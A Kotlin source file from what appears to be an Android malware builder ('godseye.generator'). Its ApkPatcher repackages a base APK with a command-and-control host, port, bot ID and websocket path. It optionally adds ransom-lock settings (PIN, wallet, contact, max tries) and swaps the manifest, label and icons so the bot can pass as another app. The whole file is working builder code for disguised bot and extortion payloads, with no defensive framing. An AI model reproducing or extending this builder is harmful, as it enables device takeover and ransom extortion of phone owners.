package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>,
    val versionName: String = "1.0",
    val versionCode: Int    = 1,
    val lockPin: String  = "",
    val wallet: String   = "",
    val contact: String  = "",
    val maxTries: Int    = 5
)

object ApkPatcher {

    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): ByteArray {
        val cfg = buildString {
            append("{\"c2_host\":\"${spec.c2Host}\"")
            append(",\"c2_port\":${spec.c2Port}")
            append(",\"bot_id\":\"${spec.botId}\"")
            append(",\"gen_id\":\"${spec.genId}\"")
            append(",\"token_hash\":\"${spec.tokenHash}\"")
            append(",\"scheme\":\"${spec.scheme}\"")
            append(",\"path\":\"/ws\"")
            if (spec.lockPin.isNotBlank()) {
                append(",\"lock_pin\":\"${spec.lockPin}\"")
                append(",\"wallet\":\"${spec.wallet}\"")
                append(",\"contact\":\"${spec.contact}\"")
                append(",\"max_tries\":${spec.maxTries}")
            }
            append("}")
        }.toByteArray(Charsets.UTF_8)

        val out = File(workDir, "patched.apk").apply { delete() }

        ZipInputStream(baseApk.inputStream()).use { zin ->
            ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    if (name == "assets/config.json") data = cfg

                    if (name == "AndroidManifest.xml") data = ManifestPatch.patch(data, spec)

                    if (name.endsWith(".png") && spec.iconSet.isNotEmpty()) {
                        val bucket = spec.iconSet.keys.firstOrNull { name.startsWith(it) }
                        if (bucket != null) data = spec.iconSet[bucket]!!
                    }

                    val entry = ZipEntry(name)
                    if (e.method == ZipEntry.STORED) {
                        entry.method = ZipEntry.STORED
                        entry.size = data.size.toLong()
                        entry.compressedSize = data.size.toLong()
                        entry.crc = crc32(data)
                    } else {
                        entry.method = ZipEntry.DEFLATED
                    }
                    zout.putNextEntry(entry)
                    zout.write(data)
                    zout.closeEntry()
                    zin.closeEntry()
                    e = zin.nextEntry
                }
            }
        }
        return out.readBytes()
    }

    private fun crc32(b: ByteArray): Long {
        val c = CRC32(); c.update(b); return c.value
    }
}